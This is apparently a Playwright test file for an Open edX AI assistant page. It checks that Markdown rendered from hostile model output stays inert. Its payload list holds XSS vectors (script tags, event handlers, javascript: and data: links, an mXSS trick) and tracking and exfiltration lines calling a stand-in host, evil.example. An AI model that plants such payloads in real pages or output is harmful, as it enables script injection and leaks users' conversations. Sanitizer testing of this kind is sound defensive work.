"""Malicious content on the assistant page stays inert in Chromium.

Assistant messages carry HTML produced by the real ``render_markdown`` from
hostile model output; course strings come from the real template. Nothing may
run script, load third-party resources or keep a dangerous URL or attribute.
The chat endpoints are mocked by ``LmsHttp`` (``tests/dom/conftest.py``).
"""

from urllib.parse import urlsplit

from playwright.sync_api import expect

from tests.dom.conftest import ORIGIN, answer_reply, assistant_message, render_page, user_message

# Hostile model output (Markdown with raw HTML) and the label of each payload.
MALICIOUS_ANSWERS = [
    '<script>window.__xss = "script"</script>',
    '<img src="x" onerror="window.__xss = \'img\'">',
    '<svg onload="window.__xss = \'svg\'"><circle r="5"></circle></svg>',
    "<iframe src=\"javascript:window.__xss = 'iframe'\"></iframe>",
    "[markdown javascript link](javascript:window.__xss='md-link')",
    "<a href=\"javascript:window.__xss = 'raw-link'\">raw javascript link</a>",
    "<a href=\"JaVaScRiPt:window.__xss = 'mixed-case'\">mixed case link</a>",
    "[data link](data:text/html;base64,PHNjcmlwdD5wYXJlbnQuX194c3M9MTwvc2NyaXB0Pg==)",
    "<details open ontoggle=\"window.__xss = 'details'\"><summary>s</summary>x</details>",
    "![tracker](https://evil.example/pixel.png?leak=conversation)",
    '<p style="background:url(https://evil.example/bg.png)" onclick="window.__xss = \'p\'">styled</p>',
    '<form action="https://evil.example/"><input name="q"><button>go</button></form>',
    "<style>body { background: url(https://evil.example/css.png) }</style>",
    '<object data="https://evil.example/x.swf"></object><embed src="https://evil.example/y">',
    "<link rel=\"stylesheet\" href=\"https://evil.example/x.css\"><base href=\"https://evil.example/\">",
    "<math><mtext><table><mglyph><style><img src=x onerror=\"window.__xss = 'mxss'\">",
    '<a href="https://example.com/ok" target="_blank" onmouseover="window.__xss = \'hover\'">safe link</a>',
]

FORBIDDEN_ELEMENTS = (
    "script, img, svg, iframe, object, embed, form, input, button, style, link, base, "
    "details, math, video, audio, source"
)


def evil_requests(page):
    """Collects every request the page sends to a host other than the mocked LMS."""
    urls = []
    page.on(
        "request",
        lambda request: urls.append(request.url)
        if urlsplit(request.url).netloc != urlsplit(ORIGIN).netloc
        else None,
    )
    return urls


def assert_inert(assistant, foreign_requests):
    transcript = assistant.transcript
    expect(transcript.locator(FORBIDDEN_ELEMENTS)).to_have_count(0)
    dangerous_attributes = transcript.evaluate(
        """root => Array.from(root.querySelectorAll('*')).flatMap(element =>
            Array.from(element.attributes)
                .map(attribute => attribute.name)
                .filter(name => name.startsWith('on') || name === 'style' || name === 'target'
                    || name === 'src' || name === 'srcdoc' || name === 'action')
                .map(name => element.tagName + '[' + name + ']'))"""
    )
    assert dangerous_attributes == []
    links = transcript.locator(".openedx-ai-assistant__message--assistant a")
    for index in range(links.count()):
        link = links.nth(index)
        href = link.get_attribute("href")
        if href is not None:
            assert urlsplit(href).scheme in {"http", "https", "mailto"}, href
            assert link.get_attribute("rel") == "noopener noreferrer nofollow"
        # Activating a link must not run anything (links without href do nothing).
        if href is None:
            link.click()
        else:
            link.hover()
    assistant.page.wait_for_timeout(200)
    assert assistant.page.evaluate("window.__xss") is None
    assert foreign_requests == []


def test_malicious_assistant_markdown_in_history_is_inert(assistant):
    foreign_requests = evil_requests(assistant.page)
    messages = []
    for answer in MALICIOUS_ANSWERS:
        messages.extend([user_message("Tell me something"), assistant_message(answer)])
    assistant.lms.history_reply = (200, {"messages": messages})

    assistant.open()

    expect(assistant.bubbles).to_have_count(2 * len(MALICIOUS_ANSWERS))
    assert_inert(assistant, foreign_requests)
    # Safe parts of the payloads are still shown as text.
    expect(assistant.transcript.get_by_text("safe link")).to_have_attribute(
        "href", "https://example.com/ok"
    )
    expect(assistant.transcript.get_by_text("markdown javascript link")).to_have_count(1)


def test_malicious_assistant_answer_to_an_ask_is_inert(assistant):
    foreign_requests = evil_requests(assistant.page)
    answer = "\n\n".join(MALICIOUS_ANSWERS)
    assistant.lms.ask_replies.append(answer_reply("Show me tricks", answer))
    assistant.open()

    assistant.question.fill("Show me tricks")
    assistant.send.click()

    expect(assistant.bubbles).to_have_count(2)
    assert_inert(assistant, foreign_requests)


def test_course_name_with_markup_is_shown_as_text(assistant):
    course_name = '<img src="x" onerror="window.__xss = \'course\'"><script>window.__xss = "c"</script>'
    assistant.lms.page_html = render_page(assistant.user, course_name=course_name)

    assistant.open()

    expect(assistant.page.locator(".openedx-ai-assistant__course")).to_have_text(course_name)
    expect(assistant.root.locator("img, script")).to_have_count(0)
    assistant.page.wait_for_timeout(200)
    assert assistant.page.evaluate("window.__xss") is None
